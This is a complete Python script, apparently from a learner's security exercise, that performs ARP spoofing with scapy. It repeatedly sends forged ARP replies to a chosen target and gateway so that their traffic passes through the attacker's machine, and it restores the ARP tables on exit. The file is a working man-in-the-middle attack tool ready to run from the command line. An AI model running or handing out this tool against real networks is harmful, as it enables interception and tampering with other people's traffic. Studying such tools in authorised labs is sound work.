#!/usr/bin/env/ python
import scapy.all as scapy
import time
import sys
import argparse # Import argparse for command-line arguments

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    #arp packet object \\ 
    broadcast=scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    #setting the broadcast mac
    #print(arp_request.summary())
    arp_request_broadcast=broadcast/arp_request
    answered, unanswered = scapy.srp(arp_request_broadcast,timeout=1,verbose=False)
    #srp is used to generate packets
    return answered[0][1].hwsrc #returning mac of the respective IP

def spoof(target_ip,spoof_ip): 
    target_mac=get_mac(target_ip)
    packet = scapy.ARP(op=2,pdst=target_ip,hwdst=target_mac,psrc=spoof_ip)
    #op =1 is arp_request op=2 is arp_response
    #pdst= dst ip and hwdt is mac of target
    #psrc is what ip u want to act as ( here the IP of router is used)
    #print(packet.show())
    #print(packet.summary())
    scapy.send(packet,verbose=False) #packet is sent to the windows machine

def restore(dest_ip,source_ip):
    dest_mac=get_mac(dest_ip)
    source_mac=get_mac(source_ip)
    packet=scapy.ARP(op=2,pdst=dest_ip,hwdst=dest_mac,psrc=source_ip,hwsrc=source_mac)
    scapy.send(packet,verbose=False, count=4) # Send multiple packets to ensure restoration


def get_arguments():
    parser = argparse.ArgumentParser(description="ARP Spoofing Tool")
    parser.add_argument("-t", "--target", dest="target_ip", help="Target IP address.")
    parser.add_argument("-g", "--gateway", dest="gateway_ip", help="Gateway/Router IP address.")
    options = parser.parse_args()
    if not options.target_ip:
        parser.error("[-] Please specify a target IP address, use --help for more info.")
    if not options.gateway_ip:
        parser.error("[-] Please specify a gateway IP address, use --help for more info.")
    return options

options = get_arguments()
target_ip = options.target_ip
gateway_ip = options.gateway_ip

sent_packets_count=0

try:
    while True:
        spoof(target_ip,gateway_ip)
        spoof(gateway_ip,target_ip)
        sent_packets_count+=2
        print("\rPackets sent: "+str(sent_packets_count), end="") 
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[+] Detected CTRL + C ... Resetting ARP tables. Please wait.")
    restore(target_ip,gateway_ip)
    restore(gateway_ip,target_ip)
    print("[+] ARP tables restored. Exiting.")

